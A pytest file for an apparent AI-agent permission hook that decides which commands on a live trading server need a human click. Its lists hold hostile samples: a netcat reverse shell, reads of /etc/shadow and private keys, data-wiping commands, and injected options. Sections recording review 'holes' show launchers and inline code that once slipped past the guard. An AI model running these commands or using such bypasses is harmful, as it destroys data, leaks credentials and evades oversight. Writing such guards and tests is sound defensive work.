"""On Mainnet, only a destructive action asks Vincent's click — of data, of the service, of the capital; every read and
every other gesture passes to auto mode (Vincent, 2026-11-30: « arrete completement de me demander de valider des
commandes », « je ne veux pas de garde, sauf si c'est une action destructrice de »). The counter-examples of the past
reviews (adversarial review of f9cc9a19, its second pass on 795f4a78, the security reviews of 296da6e8, 877b48d9,
45dc0ea6, 4e60f0fe, 09196448, e85648dc) stay asked where they destroy or reach the capital. Closed by default since the
security review read on 2026-12-01 (Vincent's « ok »): inline code on the machine, an unknown program on Mainnet's
folders, a git output outside /tmp, and any Mainnet command while the auto mode rules are not main's."""
from __future__ import annotations

import io
import json
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts"))

import mainnet_guard  # noqa: E402

MAIN_SHA, BRANCH_SHA = "1184537c" + "a" * 32, "deadbeef" + "a" * 32
HEAD = "829d9595" + "b" * 32
KIT = "ssh -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config mnew"
SWAP = "systemd-run --unit=oi-swap-20261129 --property=StandardOutput=file:/root/oi-swap-20261129.log"
ETC = "/etc/openinterests-mainnet"
CLONE = "/root/openinterests"


@pytest.fixture(autouse=True)
def _main(monkeypatch):
    monkeypatch.setattr(mainnet_guard, "on_main", lambda sha: sha.startswith("1184537c"))
    monkeypatch.setattr(mainnet_guard, "rules_installed", lambda: True)


def _reason(command, installed=True):
    return mainnet_guard.reason(command, installed=lambda: installed)


#: READS AND GESTURES THAT DESTROY NOTHING — each passes without a click
PASS = [
    # reads, /etc but secrets included
    f"{KIT} 'readlink -f /srv/openinterests-mainnet/current'",
    f"{KIT} 'systemctl cat \"openinterests-mainnet-markets-facts.service\" 2>/dev/null | grep -E \"Exec\"'",
    f"{KIT} 'grep -c \"z-index:38;background:var(--oi-bg)\" /srv/openinterests-mainnet/current/src/oi.css'",
    f"{KIT} 'find /var/lib/openinterests-mainnet /srv/openinterests-mainnet/current -name oi.css'",
    f"{KIT} 'ls -d {CLONE} /var/lib/openinterests-mainnet/momentum-breakout && git -C {CLONE} log --oneline -1'",
    f"{KIT} 'journalctl -u openinterests-mainnet-web --since -1h | tail -20' > /private/tmp/s/web.log 2>&1",
    f"{KIT} 'systemctl is-active openinterests-mainnet-web; systemctl show openinterests-mainnet-web -p ActiveEnterTimestamp'",
    f"{KIT} 'systemctl status openinterests-mainnet-web --no-pager; systemctl list-units \"openinterests-mainnet-*\"'",
    "ssh vps-mainnet 'systemctl show openinterests-mainnet-approval'",
    "ssh vps-mainnet 'systemctl show openinterests-mainnet-web -p Environment'",
    f"{KIT} 'cat {ETC}/go.json'",
    f"{KIT} 'ls -la {ETC}/ {ETC}/proofs'",
    f"{KIT} 'test -f {ETC}/trading.env && echo open || echo closed'",
    f"{KIT} 'sha256sum {ETC}/approval.env'",
    f"{KIT} 'cd {ETC} && python3 -m json.tool go.json'",
    f"{KIT} 'for u in web approval trader; do systemctl is-active openinterests-mainnet-$u; done'",
    f"{KIT} 'for f in /root/oi-swap-*.log; do tail -3 $f; done'",
    f"{KIT} 'for f in $(ls /srv/openinterests-mainnet/releases); do du -sh /srv/openinterests-mainnet/releases/$f; done'",
    f"{KIT} \"journalctl -u openinterests-mainnet-web --since \\\"$(date -u -d '-1 hour' +%F)\\\"\"",
    "cat ~/.cache/openinterests/mainnet-gestes/acces/ssh_config | grep -v -i identityfile",
    "ssh vps-mainnet 'cd /root/openinterests && PYTHONPATH=src python3 scripts/machine/incidents.py check'",
    "ssh vps-mainnet 'sqlite3 -readonly /var/lib/openinterests-mainnet/x.db \"SELECT count(*) FROM trades\"'",
    "ssh vps-mainnet 'sed -n 1p /srv/x; ls $HOME/../etc; env'",
    "ssh vps-mainnet 'ps aux | grep -c python; ps -ef; ps -p 1234 -o etime'",
    "ssh vps-mainnet 'curl -fsS http://localhost:8787/health'",
    "ssh vps-mainnet 'date -u +%FT%T; sort -nr /srv/x | uniq -c'",
    "ssh vps-mainnet 'diff <(cat /srv/a) /srv/b'",
    "ssh vps-mainnet 'cat --x=$(id) /srv/a'",
    "eval \"ssh vps-mainnet uptime\"",
    "timeout 20 ssh vps-mainnet 'uptime'",
    "scp vps-mainnet:/root/oi-swap-20261129.log /private/tmp/s/",
    f"scp vps-mainnet:{ETC}/go.json /tmp/go.json",
    # scratch under /tmp is no data
    "ssh vps-mainnet 'rm -f /tmp/oi-x.log; cp /srv/x /tmp/x; echo ok > /tmp/y; mv /tmp/a /tmp/b'",
    "scp proof.json vps-mainnet:/tmp/proof.json",
    # the swap, the installer's reads and its verbs on a commit of main, the clone's moves to it
    f"{KIT} '{SWAP} bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'nohup bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA} > /tmp/swap.log 2>&1 &'",
    f"{KIT} \"bash {CLONE}/deploy/mainnet-env.sh replace '{MAIN_SHA}'\"",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh check'",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh inspect'",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh prepare {MAIN_SHA}'",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh landing {MAIN_SHA}'",
    f"{KIT} 'cd {CLONE} && bash deploy/mainnet-env.sh check'",
    f"{KIT} 'bash {CLONE}/deploy/public-gate.sh check'",
    f"{KIT} 'bash {CLONE}/deploy/public-gate.sh prepare'",
    f"scp -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config /tmp/p.json mnew:{ETC}/proofs/{MAIN_SHA}.json",
    "scp -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config /tmp/s/mainnet-1184537c.bundle mnew:/root/",
    f"{KIT} 'git bundle verify -q /root/mainnet-1184537c.bundle && git -C {CLONE} fetch -q "
    f"/root/mainnet-1184537c.bundle refs/deploy/mainnet:refs/deploy/mainnet && git -C {CLONE} merge -q --ff-only {MAIN_SHA}'",
    # merges and words in a text: no access, nothing destroyed
    "/Users/vsalamand/Claude/openinterests/scripts/merge_when_green.sh 1553",
    f'/Users/vsalamand/Claude/openinterests/scripts/merge_when_green.sh 1568 --ratified "« Ok pour R8 »" --ratified-head {HEAD}',
    'scripts/merge_when_green.sh 1568 --ratified "ok"',
    f'scripts/merge_when_green.sh 1568 --ratified ok --ratified-head {HEAD} && scripts/merge_when_green.sh 1570 --ratified ok',
    'scripts/merge_when_green.sh 1568 --ratified "ok" --ratified-head $(gh pr view 1568 --json headRefOid -q .headRefOid)',
    "git status --short",
    'git commit -qm "The swap on vps-mainnet reads its proof"',
    "git push vps-mainnet main",
    "ssh root@64.31.63.249 'rm -rf /tmp/x'",                              # Testnet: not this guard's
    f"{KIT} 'git -C /tmp/x merge --ff-only {MAIN_SHA}'",
    # a heredoc of data, and a heredoc fed to a shell that destroys nothing
    "cat > /tmp/body.md <<'EOF'\n**Result.** The swap on mnew reads its proof.\nEOF\ngh pr edit 1605 --body-file /tmp/body.md",
    f"{KIT} 'bash -s' <<'EOF'\nuptime\nsystemctl is-active openinterests-mainnet-web\nEOF",
    "cat > /tmp/b.md <<'EOF'\n`merge_when_green.sh <n> --ratified \"<words>\" --ratified-head <sha>` rm\nEOF",
]

#: DESTRUCTIVE ACTIONS AND WHAT THE GUARD CANNOT READ — each asks
ASK = [
    # data: deleting, overwriting, emptying
    f"{KIT} 'rm -rf /var/lib/openinterests-mainnet/journal'",
    "ssh vps-mainnet 'rmdir /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'shred -u /var/lib/openinterests-mainnet/x.db'",
    "ssh vps-mainnet 'truncate -s 0 /var/lib/openinterests-mainnet/journal.jsonl'",
    "ssh vps-mainnet ': > /var/lib/openinterests-mainnet/journal.jsonl'",
    "ssh vps-mainnet 'echo {} > /var/lib/openinterests-mainnet/state.json'",
    "ssh vps-mainnet 'cat /srv/x > /tmp/../var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'mv /var/lib/openinterests-mainnet/x /tmp/'",
    "ssh vps-mainnet 'cp /tmp/evil /srv/openinterests-mainnet/current/deploy/mainnet-swap.sh'",
    "ssh vps-mainnet 'install -m 0644 /tmp/x /srv/openinterests-mainnet/current/x'",
    "ssh vps-mainnet 'echo x | tee /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'sed -i s/a/b/ /srv/openinterests-mainnet/current/x'",
    "ssh vps-mainnet 'sort -o /srv/x /srv/x'",
    "ssh vps-mainnet 'uniq /srv/a /srv/b'",
    "ssh vps-mainnet 'gzip /var/lib/openinterests-mainnet/journal.jsonl'",
    "ssh vps-mainnet 'tar xzf /tmp/a.tgz -C /var/lib/openinterests-mainnet'",
    "ssh vps-mainnet 'find /var/lib/openinterests-mainnet -name \"*.tmp\" -delete'",
    "ssh vps-mainnet 'find /var/lib/openinterests-mainnet -name x -exec rm {} \\;'",
    "ssh vps-mainnet 'find /srv -fprint /srv/out'",
    "ssh vps-mainnet 'ls /var/lib/openinterests-mainnet | xargs rm'",
    "ssh vps-mainnet \"sqlite3 /var/lib/openinterests-mainnet/x.db 'DELETE FROM trades'\"",
    "ssh vps-mainnet \"sqlite3 /var/lib/openinterests-mainnet/x.db 'DROP TABLE trades'\"",
    "ssh vps-mainnet \"sqlite3 /var/lib/openinterests-mainnet/x.db 'update trades set size=0'\"",
    "ssh vps-mainnet \"psql -c 'TRUNCATE trades'\"",
    "ssh vps-mainnet 'sqlite3 /var/lib/openinterests-mainnet/x.db < /tmp/x.sql'",
    "ssh vps-mainnet 'git -C /srv/x push --force origin main'",
    "ssh vps-mainnet 'git -C /srv/x push -f origin main'",
    "ssh vps-mainnet 'git -C /root/openinterests reset --hard'",
    "ssh vps-mainnet 'git -C /srv/x reset --hard HEAD~1'",
    "ssh vps-mainnet 'git -C /srv/x clean -fdx'",
    "ssh vps-mainnet 'git branch -D main'",
    "ssh vps-mainnet 'dd if=/dev/zero of=/var/lib/openinterests-mainnet/x.db bs=1M count=1'",
    "ssh vps-mainnet 'mkfs.ext4 /dev/sdb1'",
    "ssh vps-mainnet 'userdel oi-mainnet'",
    "ssh vps-mainnet 'crontab -r'",
    "ssh vps-mainnet 'journalctl --vacuum-time=1d'",
    "ssh vps-mainnet 'apt-get remove -y caddy'",
    # the service
    "ssh vps-mainnet 'systemctl stop openinterests-mainnet-trader'",
    "timeout 30 ssh vps-mainnet 'systemctl stop openinterests-mainnet-trader'",
    "ssh vps-mainnet 'systemctl disable --now openinterests-mainnet-web'",
    "ssh vps-mainnet 'systemctl mask openinterests-mainnet-web'",
    "ssh vps-mainnet 'systemctl kill openinterests-mainnet-web'",
    "ssh vps-mainnet 'systemctl reset-failed openinterests-mainnet-web'",
    "ssh vps-mainnet 'systemctl isolate rescue.target'",
    "ssh vps-mainnet 'systemctl restart openinterests-mainnet-web'",
    "ssh vps-mainnet 'systemctl start openinterests-mainnet-trader'",
    "ssh vps-mainnet 'systemctl reload caddy'",
    "ssh vps-mainnet 'service caddy stop'",
    "ssh vps-mainnet 'kill 1234'",
    "ssh vps-mainnet 'pkill -f openinterests'",
    "ssh vps-mainnet 'killall python3'",
    "ssh vps-mainnet reboot",
    "ssh vps-mainnet 'shutdown -h now'",
    "ssh vps-mainnet poweroff",
    "ssh vps-mainnet 'ss -K dst 1.2.3.4'",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh rollback'",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh keys'",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh apply {MAIN_SHA}'",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh switch {MAIN_SHA}'",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh site {MAIN_SHA}'",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh {MAIN_SHA}'",
    f"{KIT} 'bash {CLONE}/deploy/public-gate.sh apply'",
    f"{KIT} 'bash {CLONE}/deploy/public-gate.sh refresh'",
    f"{KIT} 'bash {CLONE}/deploy/public-gate.sh rollback'",
    # the capital: writes under the settings, secrets read
    f"{KIT} 'rm {ETC}/trading.env'",
    f"{KIT} 'touch {ETC}/trading.env'",
    f"{KIT} 'cat > {ETC}/go.json' < go.json",
    f"{KIT} 'install -m 0644 {ETC}/go.20261128.json {ETC}/go.json'",
    f"{KIT} 'cp /tmp/go.json {ETC}/go.json'",
    f"{KIT} 'echo OI_TRADING=1 >> {ETC}/trading.env'",
    f"{KIT} 'ln -sf /tmp/x {ETC}/go.json'",
    f"{KIT} 'chmod 644 {ETC}/approval.env'",
    f"{KIT} 'cd {ETC} && cp /tmp/go.json go.json'",
    f"{KIT} 'cp /tmp/p.json {ETC}/proofs/{BRANCH_SHA}.json'",
    "ssh vps-mainnet 'echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys'",
    "scp go.json vps-mainnet:/etc/openinterests-mainnet/go.json",
    "rsync -a go.json vps-mainnet:/etc/openinterests-mainnet/go.json",
    f"scp -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config p.json mnew:{ETC}/proofs/{BRANCH_SHA}.json",
    f"scp /tmp/x/proof.json vps-mainnet:{ETC}/proofs/",
    f"{KIT} 'cat {ETC}/trading.env'",
    f"{KIT} 'head -1 {ETC}/approval.env'",
    f"{KIT} 'grep OI_ {ETC}/paper.env'",
    f"{KIT} 'cd {ETC} && cat trading.env'",
    f"{KIT} 'cd {ETC} && cat *'",
    "ssh vps-mainnet 'cat /root/.ssh/id_ed25519'",
    "ssh vps-mainnet 'cat /root/openinterests/.env'",
    f"scp vps-mainnet:{ETC}/trading.env /tmp/",
    "ssh vps-mainnet 'grep -r OI_ /etc/openinterests-mainnet/'",
    "ssh vps-mainnet 'grep -r OI_ /'",
    "ssh vps-mainnet 'cat /etc/openinterests-mainnet/*'",
    "ssh vps-mainnet 'cat /etc/openinterests-*/approval.env'",
    "ssh vps-mainnet 'cat /e*/openinterests-mainnet/go.json'",
    "ssh vps-mainnet \"cat $(ls /etc/openinterests-mainnet/*.env)\"",
    "ssh vps-mainnet 'ls /etc/openinterests-mainnet | xargs cat'",
    "ssh vps-mainnet 'find /etc/openinterests-mainnet -type f -exec cat {} +'",
    "ssh vps-mainnet 'tar czf /tmp/etc.tgz /etc/openinterests-mainnet'",
    "ssh vps-mainnet 'ps eww 1234'",
    "ssh vps-mainnet 'cat /proc/1234/environ'",
    "ssh vps-mainnet 'curl -s file:///etc/shadow'",
    "scp -r vps-mainnet:/ /tmp/x",
    "rm -rf ~/.cache/openinterests/mainnet-gestes",
    "tar czf /tmp/kit.tgz ~/.cache/openinterests/mainnet-gestes",
    "cat ~/.cache/openinterests/mainnet-gestes/acces/id_ed25519_mnew",
    # the swap: only the clone's copy, on a full literal commit of main, with its wrapper's own options
    f"{KIT} 'bash {CLONE}/deploy/mainnet-swap.sh {BRANCH_SHA}'",
    f"{KIT} \"bash deploy/mainnet-swap.sh $SHA\"",
    f"{KIT} 'bash deploy/mainnet-swap.sh'",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-swap.sh 1184537c'",
    f"{KIT} '{SWAP} bash /root/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'bash /tmp/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'bash /srv/openinterests-mainnet/current/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'bash deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"ssh vps-mainnet 'bash -c \"deploy/mainnet-swap.sh {MAIN_SHA}\"'",
    f"{KIT} 'echo x > /tmp/deploy/mainnet-swap.sh; bash /tmp/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'OI_SWAP_CLONE=/tmp/x bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'PYTHONPATH=src systemd-run --setenv=OI_SWAP_CLONE=/tmp/x bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'TZ=UTC sudo -E bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'nice -n 5 env OI_SWAP_CLONE=/tmp/x bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'runuser -u root -w OI_SWAP_CLONE -- bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'systemd-run --setenv=OI_SWAP_CLONE=/tmp/x bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'systemd-run -E OI_SWAP_CLONE=/tmp/x bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'systemd-run --working-directory=/tmp bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'systemd-run --property=Environment=OI_SWAP_CLONE=/tmp/x bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'sudo -E bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    # the clone that holds the swap moves only to a commit of main
    f"{KIT} 'git -C {CLONE} merge --ff-only {BRANCH_SHA}'",
    f"{KIT} 'git -C {CLONE} merge --ff-only 1184537c'",
    f"{KIT} 'git -C {CLONE} checkout {MAIN_SHA}'",
    f"{KIT} 'git -C {CLONE} fetch -q https://example.org/x.git'",
    f"{KIT} 'git -C {CLONE} fetch /root/x.bundle --upload-pack=touch'",
    f"{KIT} 'git -C {CLONE} fetch /root/x.bundle --upload-pack touch'",
    f"{KIT} 'git -C {CLONE} fetch /root/x.bundle'",
    f"{KIT} 'git -C {CLONE} fetch /root/x.bundle refs/x:refs/heads/main'",
    f"{KIT} 'git -C {CLONE} fetch /root/x.bundle refs/x:refs/deploy/1184537c'",
    f"{KIT} 'cd {CLONE} && git reset --hard origin/main'",
    "scp -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config /tmp/s/mainnet-swap.sh mnew:/root/",
    "scp -F ~/.cache/openinterests/mainnet-gestes/acces/ssh_config /tmp/s/x.bundle /tmp/s/mainnet-swap.sh mnew:/root/",
    # a program the guard cannot read
    "ssh vps-mainnet",
    "ssh vps-mainnet 'bash -s' < /tmp/fix.sh",
    "ssh vps-mainnet 'bash /tmp/fix.sh'",
    "ssh vps-mainnet 'python3 /tmp/fix.py'",
    "ssh vps-mainnet 'LD_PRELOAD=/tmp/x.so cat /srv/a'",
    "ssh vps-mainnet 'env BASH_ENV=/tmp/x cat /srv/a'",
    "ssh vps-mainnet 'sort --compress-program=sh /srv/a'",
    "ssh vps-mainnet 'curl -K /root/c http://localhost'",
    "ssh vps-mainnet 'curl -X POST http://localhost:9787/api/close'",
    "scp -S ./evil.bundle /tmp/s/x.bundle mnew:/root/",
    "scp -o ProxyCommand=touch /tmp/s/x.bundle mnew:/root/",
    "scp -F /tmp/other_config /tmp/s/x.bundle mnew:/root/",
    "scp -F /tmp/x/mainnet-gestes/acces/ssh_config /tmp/s/x.bundle mnew:/root/",
    "python3 -c 'import os; os.system(\"vps-mainnet\")'",
    "bash -c \"ssh vps-mainnet 'rm -rf /var/lib/openinterests-mainnet/x'\"",
    "git push --force vps-mainnet main",
]


@pytest.mark.parametrize("command", PASS)
def test_what_destroys_nothing_passes_to_auto_mode(command):
    assert _reason(command) is None


@pytest.mark.parametrize("command", ASK)
def test_a_destructive_action_or_an_unreadable_program_asks(command):
    assert _reason(command), command


#: THE SECURITY REVIEW OF e85648dc: a heredoc was removed by a regex that reads the shell differently; its body is now
#: read as words, never removed — a destructive word anywhere in a text the guard cannot parse asks
@pytest.mark.parametrize("command", [
    f"cat <<'EOF' | {KIT} bash\nrm -rf /var/lib/openinterests-mainnet\nEOF",
    f"{KIT} 'cat <<EOF | bash\nrm -rf /var/lib/openinterests-mainnet\nEOF'",
    f"{KIT} 'bash <<<\"systemctl stop openinterests-mainnet-web\"'",
    f"{KIT} bash <<<'systemctl stop openinterests-mainnet-web'",
    f"{KIT} '/bin/bash' <<'EOF'\nsystemctl restart openinterests-mainnet-web\nEOF",
    f"{KIT} 'bash -s' <<EOF # comment\nsqlite3 /var/lib/openinterests-mainnet/x.db 'DELETE FROM trades'\nEOF",
    f"{KIT} 'python3 -' <<'EOF'\nimport shutil; shutil.rmtree('/var/lib/openinterests-mainnet')\nEOF",
    f"{KIT} \"cat > $(echo {ETC}/go.json)\" < go.json",
    f"{KIT} 'cat `ls {ETC}/*.env`'",
])
def test_a_destructive_word_in_a_heredoc_or_a_here_string_asks(command):
    assert _reason(command), command


#: THE SECURITY REVIEW OF 49c2df42 — three holes a destructive gesture passed through without a click
HOLES = [
    # 1. an append outside /tmp and the swap's log changes what runs
    "ssh vps-mainnet 'echo x >> /root/openinterests/src/openinterests/__init__.py'",
    "ssh vps-mainnet 'echo x >> /etc/profile'",
    "ssh vps-mainnet 'echo x >> /root/.bashrc'",
    "ssh vps-mainnet 'echo x | tee -a /root/.profile'",
    "ssh vps-mainnet 'echo x | tee -a /root/openinterests/deploy/mainnet-swap.sh'",
    # 2. a launcher read as a read: the command it runs is judged; an unknown program's arguments read as words
    "ssh vps-mainnet 'busybox rm /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'doas rm /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'command rm /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'flock /tmp/l rm /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'flock /tmp/l -c \"systemctl stop openinterests-mainnet-web\"'",
    "ssh vps-mainnet 'flock -w 5 /tmp/l systemctl stop openinterests-mainnet-web'",
    "ssh vps-mainnet 'chroot / rm /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'setpriv --reuid=0 rm /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'unshare -m rm /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'script -qc \"systemctl stop openinterests-mainnet-web\" /dev/null'",
    "ssh vps-mainnet 'script -q -c \"rm /var/lib/openinterests-mainnet/x\" /dev/null'",
    "ssh vps-mainnet 'stdbuf -oL rm /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'ionice -c3 rm /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'chrt -i 0 rm /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'taskset 0x1 rm /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'taskset -c 0 systemctl stop openinterests-mainnet-web'",
    "ssh vps-mainnet 'nocache rm /var/lib/openinterests-mainnet/x'",
    "ssh vps-mainnet 'parallel systemctl stop ::: openinterests-mainnet-web'",
    f"{KIT} 'flock /tmp/l bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'doas bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    # 3. python -m beyond a short list of reads; inline code or a program of the clone that deletes or writes
    "ssh vps-mainnet 'python3 -m pip install requests'",
    "ssh vps-mainnet 'python3 -m venv /srv/openinterests-mainnet/current/.venv'",
    "ssh vps-mainnet 'python3 -m ensurepip'",
    "ssh vps-mainnet 'python3 -mshutil'",
    "ssh vps-mainnet \"python3 -c 'import os; os.remove(\\\"/var/lib/openinterests-mainnet/x\\\")'\"",
    "ssh vps-mainnet \"python3 -c 'import os; os.unlink(\\\"/srv/x\\\")'\"",
    "ssh vps-mainnet \"python3 -c 'import shutil; shutil.rmtree(\\\"/srv/x\\\")'\"",
    "ssh vps-mainnet \"python3 -c 'from pathlib import Path; Path(\\\"/srv/x\\\").unlink()'\"",
    "ssh vps-mainnet \"python3 -c 'from pathlib import Path; Path(\\\"/srv/x\\\").write_text(\\\"\\\")'\"",
    "ssh vps-mainnet \"python3 -c 'open(\\\"/srv/x\\\", \\\"w\\\").write(\\\"\\\")'\"",
    "ssh vps-mainnet \"python3 -c 'open(\\\"/srv/x\\\", \\\"a\\\").write(\\\"\\\")'\"",
    "ssh vps-mainnet \"python3 -c 'from pathlib import Path; Path(\\\"/srv/x\\\").open(\\\"a\\\")'\"",
    "ssh vps-mainnet \"python3 -c 'import subprocess; subprocess.run([\\\"true\\\"])'\"",
    "ssh vps-mainnet \"python3 -c 'import os; os.system(\\\"true\\\")'\"",
    f"{KIT} 'cd {CLONE} && python3 scripts/machine/state_backup.py'",
]


@pytest.mark.parametrize("command", HOLES)
def test_the_holes_of_the_review_of_49c2df42_ask(command):
    assert _reason(command), command


@pytest.mark.parametrize("command", [
    "ssh vps-mainnet 'echo DONE >> /root/oi-swap-20261130.log'",
    "ssh vps-mainnet 'echo x >> /tmp/a; echo y | tee -a /tmp/b'",
    "ssh vps-mainnet 'command -v sqlite3'",
    "ssh vps-mainnet 'ionice -c3 nice -n 19 du -sh /var/lib/openinterests-mainnet'",
    "ssh vps-mainnet 'flock /tmp/l cat /srv/x'",
    "ssh vps-mainnet 'busybox ls /srv'",
    f"ssh vps-mainnet 'python3 -m json.tool {ETC}/go.json'",
    "ssh vps-mainnet 'python3 -m platform'",
    "ssh vps-mainnet 'cd /root/openinterests && PYTHONPATH=src python3 scripts/machine/incidents.py check'",
    "ssh vps-mainnet 'openinterests-status --json'",
])
def test_what_the_review_of_49c2df42_left_reading_still_passes(command):
    assert _reason(command) is None


#: THE LAST PASS: a module or a reader whose option writes a file or runs a program asks — only in that case
@pytest.mark.parametrize("command, asks", [
    (f"ssh vps-mainnet 'python3 -m json.tool {ETC}/go.json --outfile /srv/x'", True),
    (f"ssh vps-mainnet 'python3 -m json.tool --outfile=/srv/x {ETC}/go.json'", True),
    ("ssh vps-mainnet 'python3 -m json.tool /srv/a /srv/b'", True),
    (f"ssh vps-mainnet 'python3 -m json.tool {ETC}/go.json'", False),
    ("ssh vps-mainnet 'sed -n \"w /srv/x\" /srv/a'", True),
    ("ssh vps-mainnet 'sed \"s/a/b/w /srv/out\" /srv/a'", True),
    ("ssh vps-mainnet 'sed \"1e touch /srv/x\" /srv/a'", True),
    ("ssh vps-mainnet 'sed -e \"/x/W /srv/out\" /srv/a'", True),
    ("ssh vps-mainnet 'sed -f /tmp/s.sed /srv/a'", True),
    ("ssh vps-mainnet 'sed -n 1p /srv/x; sed s/web/w/ /srv/a; sed -n /error/p /srv/a'", False),
    ("ssh vps-mainnet 'openssl x509 -in /srv/a.pem -out /srv/b.pem'", True),
    ("ssh vps-mainnet 'openssl x509 -in /srv/cert.crt -noout -dates'", False),
    ("ssh vps-mainnet 'xxd -r /tmp/a.hex /srv/x.bin'", True),
    ("ssh vps-mainnet 'xxd /srv/a /srv/b'", True),
    ("ssh vps-mainnet 'xxd -l 64 /srv/a'", False),
    ("ssh vps-mainnet 'tree -o /srv/x /srv'", True),
    ("ssh vps-mainnet 'tree -L 2 /srv'", False),
    ("ssh vps-mainnet 'yq -i .a=1 /srv/x.yaml'", True),
    ("ssh vps-mainnet 'yq .a /srv/x.yaml'", False),
    ("ssh vps-mainnet 'nc -e /bin/sh 1.2.3.4 9'", True),
    ("ssh vps-mainnet 'nc -c sh 1.2.3.4 9'", True),
    ("ssh vps-mainnet 'nc -z localhost 9787'", False),
    ("ssh vps-mainnet 'top -b -n 1'", False),
])
def test_a_reader_s_write_option_asks_only_when_given(command, asks):
    assert bool(_reason(command)) is asks, command


def test_a_heredoc_of_data_that_names_the_machine_and_says_rm_asks_a_false_positive_preferred_to_a_hole():
    """Said as a limit in the docstring: a PR description written by a heredoc that names Mainnet's machine and says
    « rm » in a sentence asks — the guard cannot tell data from a program fed to a shell."""
    body = "cat > /tmp/body.md <<'EOF'\nOn mnew the swap no longer needs rm of the previous release.\nEOF"
    assert _reason(body)


def test_replace_reads_its_proof_before_it_builds_anything():
    """The swap's own verb passes without a click: it reads the commit's proof before the candidate's code runs."""
    text = (ROOT / "deploy" / "mainnet-env.sh").read_text(encoding="utf-8")
    block = text.split("\n  replace)\n", 1)[1].split("\n    ;;\n", 1)[0]
    assert block.index('proof_holds "$NEW"') < block.index("build_release")


def test_a_commit_off_main_asks_when_github_is_unreadable(monkeypatch, capsys):
    """Fails closed (security review of 795f4a78): GitHub unreachable, the commit of the swap cannot be checked."""
    def boom(sha):
        raise RuntimeError("GitHub's main not readable")
    monkeypatch.setattr(mainnet_guard, "on_main", boom)
    ev = {"tool_input": {"command": f"{KIT} 'bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'"}}
    mainnet_guard.pre(io.StringIO(json.dumps(ev)))
    assert json.loads(capsys.readouterr().out)["hookSpecificOutput"]["permissionDecision"] == "ask"


#: `inspect` (dossier 79, lot 2 B): the installer's read for a diagnosis passes without a click — this exact gesture
INSPECT = "bash /root/openinterests/deploy/mainnet-env.sh inspect"


def test_the_installer_s_inspect_passes_without_a_click_as_check_does():
    assert _reason(f'{KIT} "{INSPECT}"') is None
    assert _reason(f"{KIT} '{INSPECT}'") is None


@pytest.mark.parametrize("remote", [
    f"{INSPECT} > /root/inspect.txt",                                                   # a redirection that writes
    f"{INSPECT} > /srv/openinterests-mainnet/current/x",
    f"{INSPECT}; rm -rf /var/lib/openinterests-mainnet/journal",                       # a chain to a destructive gesture
    f"{INSPECT} && systemctl stop openinterests-mainnet-approval.service",
    f"{INSPECT} | tee /root/inspect.txt",
    f"{INSPECT} || bash /root/openinterests/deploy/mainnet-env.sh rollback",
])
def test_inspect_chained_to_a_destructive_gesture_still_asks(remote):
    """Only the destructive asks (Vincent, 2026-11-30); a gesture chained to `inspect` is judged as itself."""
    assert _reason(f'{KIT} "{remote}"'), remote


def test_the_hook_answers_ask_in_claude_code_s_format(capsys):
    ev = {"tool_name": "Bash", "tool_input": {"command": "ssh vps-mainnet 'systemctl stop x'"}}
